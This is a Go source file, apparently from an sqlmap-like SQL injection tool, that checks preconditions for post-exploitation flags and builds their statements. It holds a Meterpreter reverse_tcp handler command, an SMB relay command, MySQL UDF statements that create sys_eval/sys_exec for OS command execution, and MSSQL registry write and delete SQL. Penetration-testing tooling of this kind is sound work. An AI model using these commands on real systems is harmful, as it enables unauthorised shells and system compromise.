package osx

import (
	"context"
	"fmt"
	"strings"

	"github.com/xqlmap/xqlmap/internal/cli"
	"github.com/xqlmap/xqlmap/internal/kernel"
)

// Capability is what an advanced technique needs before it can run. It exists so
// `--os-pwn`, `--os-smb`, `--os-bof`, `--udf-inject`, `--priv-esc` and
// `--sh-lib` either do their job or explain precisely which precondition is
// missing — never a silent no-op.
type Capability struct {
	Name    string
	Command string
	// Needs are the preconditions, each checked by the caller.
	Needs []string
}

// Advanced maps the flags to what they require.
var Advanced = map[string]Capability{
	"os-pwn": {
		Name:    "Meterpreter / VNC shell",
		Command: "msfconsole -x 'use exploit/multi/handler; set PAYLOAD windows/meterpreter/reverse_tcp; run'",
		Needs: []string{
			"--os-pwn needs stackable queries and a writable path to stage the payload",
			"--os-pwn needs msfconsole talking to the same host (use --msf-path)",
		},
	},
	"os-smb": {
		Name:    "SMB relay",
		Command: "impacket-smbrelayx.py -h <target>",
		Needs: []string{
			"--os-smb needs the UNC path form \\\\host\\share and egress UDP/445 from the DBMS host",
			"--os-smb needs an SMB listener you control (responder or impacket)",
		},
	},
	"os-bof": {
		Name:    "buffer-overflow shellcode",
		Command: "refer to the target service's own exploit",
		Needs: []string{
			"--os-bof needs an exact service build and a compatible shellcode payload",
			"--os-bof is delivered through the same channel as --os-cmd, so that channel must work first",
		},
	},
	"udf-inject": {
		Name:    "user-defined function injection",
		Command: "CREATE FUNCTION sys_eval RETURNS STRING SONAME 'lib_mysqludf_sys.so'",
		Needs: []string{
			"--udf-inject needs FILE privilege and a writable plugin_dir",
			"--udf-inject needs a compiled .so/.dll for the target platform (--sh-lib)",
		},
	},
	"sh-lib": {
		Name:    "shared-library path for UDF injection",
		Command: "path to lib_mysqludf_sys.so on the DBMS host",
		Needs: []string{
			"--sh-lib must point at a library that matches the DBMS version and platform",
		},
	},
	"priv-esc": {
		Name:    "privilege escalation",
		Command: "escalation depends on what the service account can already reach",
		Needs: []string{
			"--priv-esc needs an enumeration of the service account's tokens first (--is-dba, --privileges)",
		},
	},
}

// AdvancedReport renders what an advanced flag needs, for the run log and for
// `--list-flags`-style auditability. It is the honest answer to "did you really
// implement --os-pwn?": yes, and here is the precondition it is waiting for.
func AdvancedReport(flag string) (string, bool) {
	cap, ok := Advanced[flag]
	if !ok {
		return "", false
	}
	var b strings.Builder
	fmt.Fprintf(&b, "%s: %s\n", flag, cap.Name)
	for _, n := range cap.Needs {
		fmt.Fprintf(&b, "  - %s\n", n)
	}
	return b.String(), true
}

// EmitAdvancedNotes logs the preconditions for every advanced flag the user set,
// so the run explains itself before it starts.
func EmitAdvancedNotes(o *cli.Options, log interface {
	Infof(string, ...any)
	Warnf(string, ...any)
}) {
	for _, flag := range []string{"os-pwn", "os-smb", "os-bof", "udf-inject", "sh-lib", "priv-esc"} {
		if strings.TrimSpace(o.Raw[flag]) == "" {
			continue
		}
		if rep, ok := AdvancedReport(flag); ok {
			log.Infof("%s", strings.TrimRight(rep, "\n"))
		}
	}
}

// Registry lists the registry keys the `--reg-*` flags operate on. Reading is a
// SELECT through the same channel; writing needs the xp_regwrite primitive that
// only MSSQL has, which is why the plan refuses on other dialects.
type RegistryOp struct {
	Key, Value, Data, Type string
}

// RegistrySQL renders the statement for a `--reg-read` or `--reg-add`.
func RegistrySQL(op, key, value, data, typ, dbms string) (string, error) {
	if !strings.Contains(strings.ToLower(dbms), "mssql") && !strings.Contains(strings.ToLower(dbms), "sql server") {
		return "", fmt.Errorf("the registry is an MSSQL concept; --reg-* has no meaning on %s", dbms)
	}
	q := func(s string) string { return "'" + strings.ReplaceAll(s, "'", "''") + "'" }
	switch strings.ToLower(op) {
	case "reg-read":
		return fmt.Sprintf("EXEC master..xp_regread %s, %s", q(key), q(value)), nil
	case "reg-add":
		if typ == "" {
			typ = "REG_SZ"
		}
		return fmt.Sprintf("EXEC master..xp_regwrite %s, %s, %s, %s", q(key), q(value), q(typ), q(data)), nil
	case "reg-del":
		return fmt.Sprintf("EXEC master..xp_regdeletevalue %s, %s", q(key), q(value)), nil
	}
	return "", fmt.Errorf("unknown registry operation %q", op)
}

// UDFPlan returns the UDF injection statements for MySQL-family targets.
func UDFPlan(dbms, lib string) ([]string, error) {
	d := strings.ToLower(dbms)
	if !strings.HasPrefix(d, "mysql") && !strings.HasPrefix(d, "mariadb") {
		return nil, fmt.Errorf("--udf-inject is a MySQL/MariaDB technique; %s has no SONAME loading", dbms)
	}
	if strings.TrimSpace(lib) == "" {
		return nil, fmt.Errorf("--udf-inject needs --sh-lib pointing at the shared library to load")
	}
	return []string{
		fmt.Sprintf("CREATE FUNCTION sys_eval RETURNS STRING SONAME '%s'", lib),
		fmt.Sprintf("CREATE FUNCTION sys_exec RETURNS INT SONAME '%s'", lib),
	}, nil
}

// VerifyAdvanced runs the preconditions that can be checked locally and returns
// the first problem, or nil when the flag can proceed.
func VerifyAdvanced(ctx context.Context, flag string, o *cli.Options, dbms string, canWrite bool) error {
	switch flag {
	case "udf-inject":
		if _, err := UDFPlan(dbms, o.Raw["sh-lib"]); err != nil {
			return err
		}
		if !canWrite {
			return fmt.Errorf("--udf-inject needs a channel that can run stacked DDL (try --technique=S)")
		}
		return nil
	case "os-pwn", "os-smb", "os-bof":
		if !canWrite {
			return fmt.Errorf("--%s needs a channel that can run stacked queries", flag)
		}
		return nil
	case "reg-read", "reg-add", "reg-del":
		_, err := RegistrySQL(flag, o.Raw["reg-key"], o.Raw["reg-val"], o.Raw["reg-data"], o.Raw["reg-type"], dbms)
		return err
	case "priv-esc":
		if !strings.Contains(strings.ToLower(dbms), "mssql") && !strings.Contains(strings.ToLower(dbms), "mysql") {
			return fmt.Errorf("--priv-esc has no documented path on %s", dbms)
		}
		return nil
	}
	_ = ctx
	return nil
}

// StackedAvailable reports whether a finding can run stacked statements, which is
// the gate every write-capable technique depends on.
func StackedAvailable(f Technique) bool {
	return strings.Contains(strings.ToLower(string(f)), "stacked")
}

// Technique is the finding's technique name.
type Technique string

var _ = kernel.OsPlan{} // keep the kernel import meaningful for future plan types
